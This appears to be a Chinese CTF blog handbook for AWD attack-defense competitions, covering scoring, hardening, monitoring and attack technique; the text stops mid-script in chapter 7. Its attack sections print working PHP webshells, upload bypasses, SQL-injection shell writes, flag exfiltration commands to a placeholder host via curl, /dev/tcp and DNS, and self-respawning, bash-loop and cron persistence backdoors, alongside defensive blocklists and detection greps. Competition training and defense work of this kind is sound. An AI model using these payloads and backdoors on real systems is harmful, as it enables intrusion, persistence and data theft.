---
title: "AWD 攻防手册：从开赛前准备、备份改口令到 flag 攻防与赛后复盘（12 章完整版）"
date: 2026-10-17 21:56:00 +0800
categories: [Web]
tags: [AWD, 攻防赛, 学习资料, 权限维持, 监控溯源, check机]
---

{% raw %}
一份从开赛前到比赛结束都能照着做的 AWD 攻防手册，把旧版三篇（资源、详细讲解、知识体系）合并成十二章。开头给阅读顺序：第一次读第 1、2 章打底，赛前只看第 3 章和第十一章清单，赛后用第 8 章复盘。内容覆盖三种分数与 check 机三段式、开局 15 分钟的备份/改口令/上监控、源码审计与上传绕过/RCE/SQL 注入、权限维持与 flag 轮换、防御监控与溯源、赛后复盘清单，末尾附工具仓库与 CTFHub 竞赛规则资料表（star 数与提交时间为 2026-10-17 实测）。

这是一本从开赛前到比赛结束的完整操作手册。旧的三篇（资源、详细讲解、知识体系）已合并进本文并删除，备份在 `AWD-旧版备份/`。
阅读顺序：第一次读第 1、2 章打底；比赛前只读第 3 章和第十一章清单；赛后用第 8 章复盘。

## 全景

```
mindmap
  root((AWD))
    认知
      三种分数
      check机三段式
      边际收益
    准备
      环境搭建
      靶场
      工具链
    开局15分钟
      备份
      改口令
      上监控
    攻击
      源码审计
      上传绕过
      RCE
      SQL注入
      权限维持
    防御
      加固优先级
      文件监控
      WAF
      清马SOP
      后门排查
      flag保护
    工程化
      脚本骨架
      去重超时
    复盘
      省赛实战
      四周计划
```

## 目录

| 章节 | 内容 | 什么时候看 |
| --- | --- | --- |
| 一 | 认知：AWD 的底层逻辑 | 入门 |
| 二 | 准备：环境、靶场、工具 | 开赛前一周 |
| 三 | 开局 15 分钟剧本 | 比赛开始 |
| 四 | 攻击 | 比赛中 |
| 五 | 防御 | 比赛中 |
| 六 | 溯源与反制 | 比赛中 |
| 七 | 工程化：脚本怎么写 | 开赛前 |
| 八 | 实战复盘 | 赛后 |
| 九 | 分工与沟通 | 组队时 |
| 十 | 失分黑名单 | 赛前念一遍 |
| 十一 | 四周训练计划 | 平时 |

## 一、认知：AWD 的底层逻辑
### 1.1 你在比赛里扮演两个角色

AWD（Attack With Defense）是线下攻防对抗赛制。每队分到一台或多台初始状态完全一致的靶机，跑着带漏洞的业务。开赛后你同时是：

- 攻击方：打别人的靶机，把 flag 提交到裁判机换攻击分
- 防守方：修自己的漏洞、保证服务活着，每轮拿防御分

关键点：你和对手的靶机一模一样。这意味着你挖到的洞，对手也能挖到；对手打你的方式，你也能用来打他。攻防在技术上是同一套知识。

### 1.2 四种赛制别搞混

| 赛制 | 特点 | 策略差异 |
| --- | --- | --- |
| AWD（经典） | 每队一台机，check 机巡检，flag 轮换 | 攻防双线，防御分稳定可拿 |
| AWDP（攻防兼备） | 攻击的同时必须提交修补方案，裁判验证补丁有效才给防御分 | 不修不给分，修的性价比更高 |
| 混战 / 大乱斗 | 没有固定靶机，互相打 | 侦察和溯源权重上升 |
| KotH（占山为王） | 抢同一台机器的控制权，按控制时长计分 | 权限维持是核心，不死马价值翻倍 |

准备方式不同：AWD 练"标准化流程"，AWDP 练"补丁写得干净"，KotH 练"后门藏得深"。

### 1.3 分数模型（先算清账再动手）

```
总分 = Σ攻击分 + Σ防御分 − Σ扣分
防御分 = 轮数 × 单轮防御分 × 服务可用率
攻击分 = 成功提交的 flag 数 × 单 flag 分
```

算一笔账（10 队、20 轮、单轮防御 50 分、单 flag 20 分）：

| 情形 | 攻击分 | 防御分 | 合计 |
| --- | --- | --- | --- |
| 只守不攻，全程可用 | 0 | 1000 | 1000 |
| 只攻不守，服务挂 8 轮 | 180 × 20 = 3600（理论上限） | 600 | 4200（但你的 flag 也被偷光） |
| 攻防均衡，打通 1 条链，服务挂 1 轮 | 9 队 × 19 轮 × 20 = 3420 | 950 | 4370 |
| 打通后被修，只有前 5 轮有效 | 9 × 5 × 20 = 900 | 950 | 1850 |

四条推论：

| 推论 | 含义 | 行动 |
| --- | --- | --- |
| 防御分线性可预测 | 活着就有，不依赖运气 | 开局全投防御 |
| 攻击分阶跃 | 打通一次就能刷，打不通是 0 | 打通前不计成本 |
| 一次宕机不可逆 | 挂 3 轮丢 150，无法补 | 改代码前先备份 |
| 攻击上限远高于防御上限 | 但前提是别把自己的 flag 送出去 | 先守后攻 |

### 1.4 check 机在做什么（防御的靶心）

每轮（常见 1~10 分钟）三件事：

- 用固定账号 / 固定接口访问你的靶机 → 判断服务是否存活
- 跑一轮功能校验（注册用户、发留言、访问页面，比对返回是否符合预期）
- 通过后写入新 flag → 加防御分

check 失败的 6 种常见原因（按实际频率排序）：

| # | 原因 | 表现 | 谁造成的 |
| --- | --- | --- | --- |
| 1 | 把漏洞文件删了 | 路由 404 | 自己 |
| 2 | 改代码改坏了逻辑 | 页面能开但功能报错 | 自己 |
| 3 | WAF 拦了 check 请求 | 403 或空白页 | 自己 |
| 4 | 数据库被改/被删 | 500 或白页 | 自己或对手 |
| 5 | 服务进程被对手打挂 | 连接超时 | 对手 |
| 6 | 权限改错（目录不可写） | 上传/写文件失败 | 自己 |

前 4 种都是自己造成的，这是新手最痛的一点：为了防守把分守没了。

### 1.5 三条铁律

- 删文件 / 关服务 / 改坏路由 = 判宕机，比被偷 flag 掉得更狠
- 加固只堵漏洞、不改业务流程，改完必须手动跑一遍
- 多数赛制明令禁止通用 WAF（会拦 check），上之前先确认规则

### 1.6 边际收益（精力分配表）

| 动作 | 耗时 | 收益 | 风险 | ROI |
| --- | --- | --- | --- | --- |
| 改所有弱口令 | 1 分钟 | 堵掉最亏的死法 | 无 | ★★★★★ |
| 备份源码 + 数据库 | 2 分钟 | 一切可回滚 | 无 | ★★★★★ |
| 打通第一条链 | 20~40 分钟 | 每轮 × N 队 | 无 | ★★★★★ |
| 上文件监控 | 3 分钟 | 阻止对手维持 | 低 | ★★★★ |
| 上传目录去执行 | 1 分钟 | 废掉整类上传漏洞 | 低 | ★★★★ |
| 手挖第二个漏洞 | 60 分钟 | 边际递减 | 无 | ★★ |
| 上通用 WAF | 10 分钟 | 可能拦 check → 归零 | 高 | ★ |
| 攻击裁判机 | 1 秒 | 直接判违规 | 极高 | 负 |

## 二、准备：环境、靶场、工具
### 2.1 环境（Windows 路线，你当前的情况）

```
# 1. 管理员 PowerShell 开 WSL2
wsl --install

# 2. 重启后设置 Linux 账号
# 3. 装 Docker Desktop，安装时勾选 "Use WSL 2 based engine"
# 4. 验证
docker --version
docker compose version
wsl -l -v
```

四个必踩的坑：

| 报错 | 原因 | 解决 |
| --- | --- | --- |
| `WSL 2 requires an update` | 内核包没装 | 下 `wsl_update_x64.msi` 安装 |
| `docker: command not found` | Docker Desktop 未启动 | 托盘启动后再试 |
| `Cannot connect to the Docker daemon` | WSL Integration 未开 | Settings → Resources → WSL Integration |
| 拉镜像极慢/超时 | 默认源在国外 | 配置镜像加速器 |

镜像加速（Docker Desktop → Settings → Docker Engine 加一段）：

```
{
  "registry-mirrors": [
    "https://docker.m.daocloud.io",
    "https://dockerproxy.com"
  ]
}
```

### 2.2 靶场：从能起一局开始

| 项目 | 命令 | 说明 |
| --- | --- | --- |
| AWDDocker `Cl0udG0d/AWDDocker` | `docker compose up -d` | 最快能跑起来。8000 Web / 8001 SSH，`ctf:test123` |
| awd-platform `zhl2008/awd-platform` | — | 带 checker + flag_server，能真计分；但停在 2022 年、依赖 Python 2 与旧 docker-py，当资料读 |
| ctf2awd `ProbiusOfficial/ctf2awd` | `git clone` 后按 README | 把普通 CTF 题改造成 AWD，2026-01 仍在更新 |
| 20190511_awd_docker `glzjin` | `docker compose up -d` | 真实赛题靶机（PHP），练"陌生源码"最接近实战 |

起 AWDDocker：

```
git clone https://github.com/Cl0udG0d/AWDDocker.git
cd AWDDocker
docker compose up -d
docker ps
curl -I http://127.0.0.1:8000
```

### 2.3 工具（按用途分，不按数量堆）

（1）监控与防守

| 项目 | star / 最后提交 | 用途 | 坑 |
| --- | --- | --- | --- |
| AoiAWD `DasSecurity-HatLab/AoiAWD` | 1111 / 2024-08 | EDR 式行为监控：Guardian（Pwn 探针）、TapeWorm（Web 探针）、RoundWorm（文件/进程探针）+ Vue 大屏 | 要 MongoDB，资源占用高，小比赛别上 |
| awd-watchbird `leohearts/awd-watchbird` | 793 / 2024-07 | PHP 通防 WAF，流量转发 + 自动换 flag，一条 `auto_prepend_file` 生效 | 会拦 check，先验证 |
| AWD_PHP_WAF `NonupleBroken/AWD_PHP_WAF` | 39 / 2019-11 | 轻量 WAF，`include` 到被保护文件 | 规则简单，易绕 |

AoiAWD 三个插件值得单独记：

- `FlagBuster`：扫出站流量里的 flag 并替换成假 flag（防止你被当跳板）
- `ZombieKiller`：检出不死马
- `KingWatcher`：赛点关键文件被替换时告警

（2）攻击脚本

| 项目 | star / 最后提交 | 内容 |
| --- | --- | --- |
| AWD-Guide `AabyssZG/AWD-Guide` | 583 / 2024-09 | ★最系统的中文 AWD 手册 + 脚本 |
| Prepare-for-AWD `admintony/Prepare-for-AWD` | 1080 / 2019-10 | `GetFlag.py`、`upload_shell.py`、`waf.php`、文件监控、日志分析 |
| awd-submit-flag `0xaww/awd-submit-flag` | 69 / 2021-06 | 自动提交模块 |
| Auto-AWD / awd-frame / WEB-AWD-Framework | 31~86 | 老框架，当模板 |

（3）一站式

| 项目 | star / 最后提交 | 说明 |
| --- | --- | --- |
| LingOps `zhanglinglingc/lingops` | 67 / 2026-07 | IP 探测、WebShell 管理、SSH 终端、基线加固、Flag 读取。Go 单文件，`127.0.0.1:8080` |

`youcs233/AWD-H1M-PRO` 在 zone.ci、cn-sec 上还被大量推荐，但仓库已 404。别浪费时间。
（4）选型决策

| 场景 | 用这个 | 为什么 |
| --- | --- | --- |
| 小比赛（<10 队） | 自写 `watch.py` + tcpdump | 零依赖，5 分钟部署 |
| 大比赛/需要溯源 | AoiAWD | 有行为链和大屏，能看出对手怎么进来的 |
| 要上 WAF | awd-watchbird 或自写 | 一条配置全局生效 |
| 批量打 | 自写脚本 | 通用框架改起来比写还慢 |
| 练手 | AWDDocker | 起得快 |

### 2.4 赛前 checklist（四类，逐项打勾）

机器

- 靶场能起来、能 SSH、能改配置文件
- 自己的工具（Burp、python、nc、tcpdump）都在
- 知道 flag 路径规则（`/flag` 还是 `/flag.txt` 还是数据库里）

脚本

- 批量脚本骨架跑通（打自己的靶机）
- 提交接口摸熟：字段名、token 位置、返回格式
- 去重、超时、日志三件套都实现
- 字典准备好（后台弱口令 + 常见路径）

信息

- 赛制规则读完（能不能上 WAF、能不能打裁判机、flag 格式）
- 网段和靶机 IP 列表确认
- 计分板地址、token 保存好

人

- 分工定好（谁守、谁攻、谁写脚本）
- 沟通方式定好（语音 + 一个共享文档记 IP 和进度）
- 明确"谁有权改线上代码"（多人同时改必翻车）

### 2.5 常用命令速查（20 条）

```
# 备份
tar -zcf /tmp/awd/backup/html_$(date +%H%M).tar.gz /var/www/html
mysqldump -uroot -p'密码' --all-databases > /tmp/awd/backup/db.sql

# 基线
ps aux > /tmp/awd/backup/ps.txt
ss -lntp > /tmp/awd/backup/port.txt
find /var/www/html -type f -newermt '-1 hour' -ls

# 战场
find / -name 'flag*' -not -path '/proc/*' 2>/dev/null
ls -la /var/www/html
cat /etc/passwd | awk -F: '$3==0{print}'

# 进程
ps aux | grep -v grep | grep -E 'while true|nohup|php.*-r'
ps -ef --forest | grep -A2 php-fpm
lsof -p 12345

# 流量
tcpdump -i eth0 -w /tmp/awd/t_%H%M.pcap 'tcp port 80'
tcpdump -r /tmp/awd/t_2030.pcap -A | grep -iE 'union|eval|system'
awk '{print $1}' /var/log/apache2/access.log | sort | uniq -c | sort -rn | head

# 文件监控
inotifywait -m -e create,modify,delete /var/www/html

# 清马
kill -9 12345 && rm -f /var/www/html/.config.php
```

## 三、开局 15 分钟剧本

原则：先保命，再想杀人。前 15 分钟所有人都在乱打，动作顺序不能乱。

| 时间 | 动作 | 命令 | 为什么现在做 |
| --- | --- | --- | --- |
| 00:00~00:02 | 建目录 + 备份 Web | `mkdir -p /tmp/awd/{backup,log,tools}`；`tar -zcf /tmp/awd/backup/html_$(date +%H%M).tar.gz /var/www/html` | 后面所有改动的回滚点，晚了就被对手改了 |
| 00:02~00:03 | 备份数据库 | `mysqldump -uroot -p'密码' --all-databases > /tmp/awd/backup/db.sql` | 数据库被清是最常见的"救不回来" |
| 00:03~00:04 | 拍基线 | `ps aux > /tmp/awd/backup/ps.txt`；`ss -lntp > /tmp/awd/backup/port.txt` | 之后靠 diff 找对手进程 |
| 00:04~00:06 | 改口令 | `passwd`；`ALTER USER 'root'@'localhost' IDENTIFIED BY 'NewPass@2026';` | 弱口令被打是零成本失分 |
| 00:06~00:08 | 摸战场 | `ss -lntp`；`find / -name 'flag*'`；`ls -la /var/www/html` | 知道 flag 在哪，才知道被打时丢什么 |
| 00:08~00:11 | 上文件监控 | 见 5.3 | 越早上，对手的马越早被清 |
| 00:11~00:13 | 挂抓包 | `nohup tcpdump -i eth0 -w /tmp/awd/log/t_%H%M.pcap 'tcp port 80' >/dev/null 2>&1 &` | 后面对手的 payload 全靠它 |
| 00:13~00:15 | 分工 + 扫段 | — | 有人专职防守，其余人才敢埋头挖洞 |

出错怎么办：

| 情况 | 处理 |
| --- | --- |
| 找不到 Web 根目录 | `ps aux \| grep -E 'apache\|nginx\|httpd'` 看 `-f` 参数或配置文件 |
| 不知道数据库密码 | `grep -rn 'password' /var/www/html --include='*.php'` |
| `find / -name flag*` 太慢 | 先 `ls /` `/root` `/tmp` `/var/www`，再 `find` 限定这几个 |
| 备份报磁盘满 | 先 `df -h`，把备份写到 `/tmp` 以外的大分区 |

第 15 分钟后：留 1 人防守 + 看流量，其余人按第四章的流程挖洞。防守位每 5 分钟跑一次第十二章的自检表。

## 四、攻击
### 4.1 通用流程（顺序不能反）

```
读源码找可控参数
  → 本地打自己靶机验证 payload 可用
  → 手动打通一台对手，确认能读到 flag
  → 封装脚本，多线程遍历所有对手 IP
  → 正则提取 flag、去重、自动提交
  → 定期重跑（每轮 flag 刷新）
```

为什么要"先打自己"：你打自己不会被计分，出错也不丢分；一旦对着对手调试 payload，等于把你的思路暴露在对方日志里。

### 4.2 源码审计五步

```
# 1. 找入口
grep -rn '\$_GET\|\$_POST\|\$_REQUEST\|\$_COOKIE\|\$_FILES' . --include='*.php'

# 2. 找 sink
grep -rn 'eval\|assert\|system\|exec\|shell_exec\|passthru\|popen\|include\|require\|unserialize' . --include='*.php'

# 3. 看全局过滤
grep -rn 'addslashes\|intval\|htmlspecialchars\|preg_match\|str_replace' . --include='*.php'

# 4. 看配置
cat config.php config.inc.php application/config/database.php 2>/dev/null
php -i | grep -E 'disable_functions|auto_prepend_file|open_basedir'

# 5. 看路由与上传目录
ls -la /var/www/html/uploads /var/www/html/upload 2>/dev/null
```

判断标准只有一条：入口变量有没有真的流到 sink。看到 `$_GET['a']` 和 `system(` 同时出现不算，要看中间有没有被 `intval` 掐死。

### 4.3 漏洞类型 × 取 flag 路径

| 漏洞 | 最短路径 | 完整示例 | 坑 |
| --- | --- | --- | --- |
| RCE | 直接读 | `/bin/cat /flag` | PATH 可能被改，用绝对路径 |
| SQL 注入 | 读文件 | `UNION SELECT 1,LOAD_FILE('/flag'),3` | `secure_file_priv` 可能挡住 |
| 文件上传 | 传短马 | `a.pphphp` → 访问 `?0=/bin/cat /flag` | 上传目录可能不给执行权限 |
| LFI | 直接包含 | `?file=/flag`；不通用 `php://filter/convert.base64-encode/resource=index.php` | flag 不一定在根目录 |
| 反序列化 | 构造链 | 见 4.8 | `s:N` 长度错一个字符就失败 |
| SSRF | 打内网 | `?url=http://127.0.0.1:6379/` | 主要用来横向第二台机器 |
| 任意文件读取 | 直接读 | `?path=../../../../flag` | 可能被 `open_basedir` 限制 |

### 4.4 文件上传（你实战过的一类，吃透这一类）

判断分支：先传 `a.pphphp`，看落盘名。

| 结果 | 说明 | 下一步 |
| --- | --- | --- |
| 落盘成 `a.php` | 单次 `str_replace('php','')` | 双写 |
| 原名不变、报错 | 白名单校验 | 走 `.htaccess` / `.user.ini` / 图片马 |
| 上传成功但访问 403 | 目录禁执行 | 换目录，或找 LFI 包含 |

双写原理：`a.pphphp` 字符序列是 `p p h p h p`，`str_replace` 从左找到第一个 `php`（第 2~4 位）删掉，剩下 `p` + `hp`，重新拼成 `php`。
六种绕过手法对照：

| 手法 | payload | 适用 |
| --- | --- | --- |
| 双写 | `a.pphphp` | 单次替换 |
| 大小写 | `a.PHP`、`a.Php` | 区分大小写的黑名单 |
| 特殊后缀 | `a.phtml`、`a.phar`、`a.pht` | 黑名单只列 `php` |
| 结尾点/空格 | `a.php.`、`a.php ` | Windows |
| 截断 | `a.php%00.jpg` | PHP < 5.3.4 |
| 配置覆盖 | `.htaccess` 加 `AddType application/x-httpd-php .jpg` | Apache + AllowOverride 开 |

短一句话木马：

```
<?=`$_GET[0]`;?>
```

- 15 字节，能塞进文件名、图片 EXIF、`User-Agent`
- 反引号是执行运算符（等价 `shell_exec`），不含 `system`/`eval` 关键词
- `?0=/bin/cat /flag` 直接执行，不依赖 POST

POST 版：

```
<?php @eval($_POST[0]);?>
```

落地三步：

```
curl "http://目标/上传路径/shell.php?0=id"
curl "http://目标/上传路径/shell.php?0=/bin/cat /flag"
# 读不到就外带，见 4.7
```

三个变体（防对手修了）：

- 只校验 Content-Type → 改 `Content-Type: image/png`，后缀留 `.php`
- Apache 允许覆盖 → 先传 `.htaccess`（内容 `AddType application/x-httpd-php .jpg`），再传 `a.jpg`
- Nginx 不解析 uploads → 用 LFI 包含图片马，或 `.user.ini` 写 `auto_prepend_file=a.jpg`

### 4.5 命令执行：无参数、无字母数字

AWD 里这类技巧的价值是绕过对手临时加的 WAF：他加了 `eval|system` 黑名单，你换取反或异或照样打。

| 类型 | 思路 | 示例 |
| --- | --- | --- |
| 无参数读目录 | 用 `localeconv()` 拿 `.`，`current()` 取出 | `?code=print_r(scandir(current(localeconv())));` |
| 无参数读文件 | `show_source()` 接 `array_rand` | `?code=show_source(array_rand(array_flip(scandir(current(localeconv())))));` |
| 取反 | 字符串按位取反 | `(~%9C%9E%93%93%8B%98%94)` 之类的 payload |
| 异或 | 两个字符异或出目标字符 | `('%08'^'@')` 得到 `a` |
| 自增 | `$_=[];$_=@"$_";$__=$_[$_>1]` 链式自增 |  |
| bashFuck | 纯 bash 拼命令，用八进制转义代替字母 | `$'\057\142\151\156\057\143\141\164' /flag` 等价 `/bin/cat /flag` |

这些是你在 CTF 里练过的，AWD 里的用法不变，唯一区别是要快：别现场推导，提前把 payload 存在笔记里。

### 4.6 SQL 注入取 flag

```
-- 1. 读文件（首选，最快）
UNION SELECT 1,LOAD_FILE('/flag'),3

-- 2. 写文件落地（有写权限时）
UNION SELECT 1,'<?=`$_GET[0]`;?>',3 INTO OUTFILE '/var/www/html/x.php'

-- 3. 堆叠执行（MySQL UDF 或 FILE 权限）
; SELECT '<?php system($_GET[0]);?>' INTO OUTFILE '/var/www/html/y.php'
```

判断顺序：`load_file` → `INTO OUTFILE` → 盲注。AWD 里盲注太慢，不划算。
`load_file` 返回 NULL 时依次排查：

| 原因 | 验证 |
| --- | --- |
| `secure_file_priv` 非空 | `SELECT @@secure_file_priv;` |
| 文件权限不允许 MySQL 用户读 | `ls -l /flag` |
| `FILE` 权限缺失 | `SHOW GRANTS;` |

### 4.7 无回显外带

```
# HTTP 外带（最通用）
cat /flag | base64 | curl -X POST --data-binary @- http://你的IP:8000/

# /dev/tcp（有 bash）
cat /flag > /dev/tcp/你的IP/9001

# DNS 外带（只放行 DNS）
cat /flag | base64 | xargs -I{} nslookup {}.你的域名
```

接收端：

```
python3 -m http.server 8000
nc -lvnp 9001
```

### 4.8 反序列化：AWD 里怎么快速构造

AWD 的反序列化题通常给你源码，套路固定：

- 找 `unserialize()` 的入口（`$_GET`/`$_POST`/`$_COOKIE`）
- 列所有类的魔术方法：`__destruct` `__wakeup` `__toString` `__call` `__invoke` `__get` `__set`
- 从 sink 反推：哪个方法里调了 `system`/`eval`/`file_put_contents`
- 连成链：`__destruct` → `__toString` → `__call` → sink
- 写脚本生成 payload（别手算长度）

模板：

```
<?php
class A {
    public $cmd;
    public function __destruct() {
        echo $this->cmd;          // 触发 __toString
    }
}
class B {
    public $str;
    public function __toString() {
        return $this->str->run(); // 触发 __call
    }
}
class C {
    public $func = 'system';
    public function run() {
        return call_user_func($this->func, $this->arg);
    }
}
// 构造链
$a = new A();
$b = new B();
$c = new C();
$c->arg = '/bin/cat /flag';
$b->str = $c;
$a->cmd = $b;
echo serialize($a);
```

长度校验（`s:12` 还是 `s:13`）永远用脚本生成，手工数一定会错——这是你在 PHPSerialize-labs 里踩过的坑。

### 4.9 SSRF 横向

AWD 里 SSRF 通常不是用来读 flag 的，而是用来打内网第二台机器：

```
?url=http://127.0.0.1:6379/          # Redis 未授权
?url=http://127.0.0.1:3306/          # 探端口
?url=file:///flag                    # 读本地文件（协议未禁时）
?url=http://169.254.169.254/latest/  # 云元数据（云上靶机）
```

### 4.10 权限维持

PHP 进程型不死马：

```
<?php
ignore_user_abort(true);
set_time_limit(0);
unlink(__FILE__);
$target = '/var/www/html/.config.php';
$code = '<?php if(md5($_GET["pass"])==="5d41402abc4b2a76b9719d911017c592"){@eval($_POST["cmd"]);} ?>';
while (1) {
    file_put_contents($target, $code);
    system('touch -m -d "2019-01-01 00:00:00" ' . $target);
    usleep(5000);
}
?>
```

访问一次本体消失，`.config.php` 5 毫秒重建。连接：`http://目标/.config.php?pass=hello&cmd=id`。
Shell 循环型：

```
nohup bash -c 'while true; do echo "<?php @eval(\$_POST[1]);?>" > /var/www/html/.x.php; sleep 1; done' >/dev/null 2>&1 &
```

Cron 型（重启也能活）：

```
(crontab -l 2>/dev/null; echo "* * * * * echo '<?php @eval(\$_POST[1]);?>' > /var/www/html/.y.php") | crontab -
```

隐藏三招：

```
touch -r /var/www/html/index.php /var/www/html/.config.php
chown www-data:www-data /var/www/html/.config.php
# 文件名用点开头，ls 默认看不到
```

### 4.11 后门 9 个"合法"藏身点

对手进了你的机器，很少只放一个 webshell。下面这些位置系统本来就合法支持，杀软不报：

| # | 位置 | 手法 | 检查 |
| --- | --- | --- | --- |
| 1 | crontab | 定时重建 | `crontab -l`；`ls /etc/cron.*` |
| 2 | systemd | 服务自启 | `systemctl list-units --type=service --state=running` |
| 3 | rc.local / init.d | 开机自启 | `cat /etc/rc.local` |
| 4 | .bashrc / profile.d | 登录触发 | `cat ~/.bashrc`；`ls /etc/profile.d/` |
| 5 | .user.ini / php.ini | `auto_prepend_file` 全局挂马 | `grep -r auto_prepend_file /var/www /etc/php*` |
| 6 | authorized_keys | SSH 免密 | `find / -name authorized_keys` |
| 7 | /etc/passwd | UID=0 账号 | `awk -F: '$3==0{print}' /etc/passwd` |
| 8 | sudoers | 提权 | `cat /etc/sudoers`；`ls /etc/sudoers.d/` |
| 9 | ld.so.preload | 劫持动态链接 | `cat /etc/ld.so.preload` |

补充：

```
ss -lntp                                                     # 对手开的 listener
mysql -uroot -p -e "SELECT * FROM mysql.event\G"             # 数据库定时事件
```

### 4.12 Pwn 方向速记

| 环节 | 要点 |
| --- | --- |
| 攻击 | 泄露 libc → 算 `system`/`/bin/sh` → ROP；堆题看 UAF / Double Free |
| 打崩风险 | 极高，libc 不对齐会把对方打挂，先拿一个队试 |
| 外带 | `cat /flag > /dev/tcp/你的IP/端口` |
| 防御 | `socat` 限频、`restart.sh` 守护、`seccomp` 限系统调用 |
| 防御风险 | seccomp 写错会把自己搞挂 |

## 五、防御
### 5.1 加固优先级

| 优先级 | 动作 | 命令 | 风险 |
| --- | --- | --- | --- |
| P0 | 改弱口令 | `passwd`；`ALTER USER` | 无 |
| P0 | 备份 | `tar`；`mysqldump` | 无 |
| P1 | 上传目录去执行 | `chmod -x`；`php_admin_flag engine off` | 低 |
| P1 | 文件监控还原 | 见 5.3 | 低 |
| P2 | 修业务漏洞 | 强转、白名单、预编译 | 中 |
| P3 | 通用 WAF | 见 5.4 | 高 |

### 5.2 上传目录去执行（性价比最高的一招）

```
chmod -x /var/www/html/uploads

printf '<Directory "/var/www/html/uploads">\n    php_admin_flag engine off\n</Directory>\n' >> /etc/apache2/apache2.conf
systemctl reload apache2
```

Nginx 对应写法：

```
location ~* ^/uploads/.*\.(php|php5|phtml|phar)$ {
    deny all;
}
```

这一招不影响任何正常业务（正常业务不会让用户在 uploads 里跑 PHP），却把整类上传漏洞废掉。

### 5.3 文件监控 + 自动还原

```
import os
import time
import shutil
import hashlib

WEB  = '/var/www/html'
BASE = '/tmp/awd/baseline'
EXTS = ('.php', '.phtml', '.phar', '.pht', '.inc')   # 后缀加全，别只盯 php

def md5(p):
    with open(p, 'rb') as f:
        return hashlib.md5(f.read()).hexdigest()

if not os.path.exists(BASE):
    shutil.copytree(WEB, BASE)
    print('[基线] 已建立', BASE)
    raise SystemExit

while True:
    for root, dirs, files in os.walk(WEB):
        for name in files:
            if not name.endswith(EXTS):
                continue
            p   = os.path.join(root, name)
            rel = os.path.relpath(p, WEB)
            b   = os.path.join(BASE, rel)
            if not os.path.exists(b):
                print('[新增删除]', p)
                os.remove(p)
            elif md5(p) != md5(b):
                print('[篡改还原]', p)
                shutil.copy2(b, p)
    time.sleep(10)
```

```
nohup python3 /tmp/awd/watch.py > /tmp/awd/log/watch.log 2>&1 &
```

它的局限（也是对手绕你的点）：

- 只认后缀，改成 `.jpg` 的马抓不到
- 10 秒轮询有窗口期
- 对手改数据库触发器它看不见

### 5.4 WAF

```
; php.ini 或 Web 根目录的 .user.ini
auto_prepend_file = /var/www/html/waf.php
```

```
<?php
$blacklist = array('eval', 'assert', 'system', 'exec', 'shell_exec',
                   'passthru', 'popen', 'proc_open', 'pcntl_exec');
$input = file_get_contents('php://input') . urldecode($_SERVER['QUERY_STRING']);
foreach ($blacklist as $w) {
    if (stripos($input, $w) !== false) {
        http_response_code(403);
        exit('blocked by waf');
    }
}
?>
```

三个事实：

- 会拦 check 机，上线前必须跑完整业务
- 黑名单永远能绕过（大小写、`chr()` 拼接、base64、取反）
- 白名单强转（intval）比正则黑名单可靠得多

强转的正确写法：

```
$id = intval($_GET['id']);                 // 数字参数
$page = in_array($_GET['page'], ['a','b']) ? $_GET['page'] : 'a';   // 枚举参数
```

### 5.5 清马 SOP

```
# 1. 存快照
ps aux > /tmp/awd/log/ps_now.txt
diff /tmp/awd/backup/ps.txt /tmp/awd/log/ps_now.txt

# 2. 找可疑进程
ps -ef --forest | grep -A2 -E 'php-fpm|apache|nginx'
ps aux | grep -v grep | grep -E 'while true|nohup|php.*-r|\.config\.php'

# 3. 杀进程树
kill -9 12345

# 4. 删文件
rm -f /var/www/html/.config.php
find /var/www/html -name '.*' -type f -newermt '-2 hours' -ls

# 5. 守着看有没有重建
inotifywait -m -e create,modify,delete /var/www/html

# 6. 列最近改动
find /var/www/html -type f -mmin -120 -ls
```

第 5 步 30 秒内还有文件冒出来 → 有第二个循环进程，回第 2 步。
常见误判：

| 现象 | 不一定是马 |
| --- | --- |
| `php-fpm` 跑满 CPU | 可能是 check 机在压测 |
| 多了 `sh -c` 进程 | 可能是自己的监控脚本 |
| 文件时间戳变了 | 可能被 `touch -r` 伪装过，看 md5 更准 |

### 5.6 flag 保护

```
chmod 400 /flag
chown root:root /flag
inotifywait -m -e access /flag
```

更狠：真 flag 移到 Web 用户读不到的路径，/flag 放假 flag。对手交假 flag，部分赛制判违规或扣分——这是防守方唯一能反向得分的手段。
前提：先确认 `/flag` 不需要被 check 机读取，否则判宕机。

### 5.7 check 模拟器

```
import requests

BASE = 'http://127.0.0.1'
paths = ['/', '/index.php', '/login.php', '/list.php?id=1']

for p in paths:
    try:
        r = requests.get(BASE + p, timeout=5)
        ok = r.status_code == 200 and len(r.text) > 100
        print('%-22s %s %d bytes  %s' % (p, r.status_code, len(r.text), 'OK' if ok else '可疑'))
    except Exception as e:
        print('%-22s 请求失败 %s' % (p, e))
```

三个标准：状态码 200、返回长度与加固前基本一致、关键业务仍能走通。

### 5.8 防守位每 5 分钟自检表

- 首页能打开（`curl -I` 看状态码）
- 登录/列表/上传等功能正常
- `watch.log` 没有大量 `[新增删除]`
- `diff` 进程基线没有陌生进程
- `ss -lntp` 没有多出来的监听端口
- `.user.ini` 里的 `auto_prepend_file` 还是你自己写的那行
- 计分板：防御分有没有掉

## 六、溯源与反制
### 6.1 抓包

```
nohup tcpdump -i eth0 -w /tmp/awd/log/traffic_%H%M.pcap 'tcp port 80 or tcp port 8080' >/dev/null 2>&1 &

tcpdump -r /tmp/awd/log/traffic_2030.pcap -A | grep -i -E 'union|select|eval|base64|system'
```

### 6.2 从日志捞对手 payload

```
# 谁在扫你
awk '{print $1}' /var/log/apache2/access.log | sort | uniq -c | sort -rn | head -20

# 带敏感词的请求
grep -aiE 'union|select|eval|system|base64|\.\./|php://' /var/log/apache2/access.log | tail -50
```

拿到后两件事：

- 复用：换 IP 打其他队
- 复现：说明这个点你也有，立刻修

### 6.3 反制边界

| 做法 | 是否允许 |
| --- | --- |
| 返回假 flag 浪费他时间 | 多数允许（看规则） |
| 记录对手 IP 报裁判 | 部分赛制允许 |
| 攻击裁判机 / 非靶机 | 一律违规 |
| 打崩对手服务 | 部分算恶意，且少一个可偷的队 |

## 七、工程化
### 7.1 脚本骨架

```
import re
import time
import logging
import requests
from concurrent.futures import ThreadPoolExecutor

# ---------- 配置区 ----------
TARGETS    = ['10.0.0.2', '10.0.0.3', '10.0.0.4']
SUBMIT_URL = 'http://10.0.0.1/submit'
TOKEN      = 'fixture-token-here'
INTERVAL   = 60
WORKERS    = 10

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s %(levelname)s %(message)s',
    handlers=[logging.FileHandler('/tmp/awd/log/run.log', encoding='utf-8'),
              logging.StreamHandler()],
)
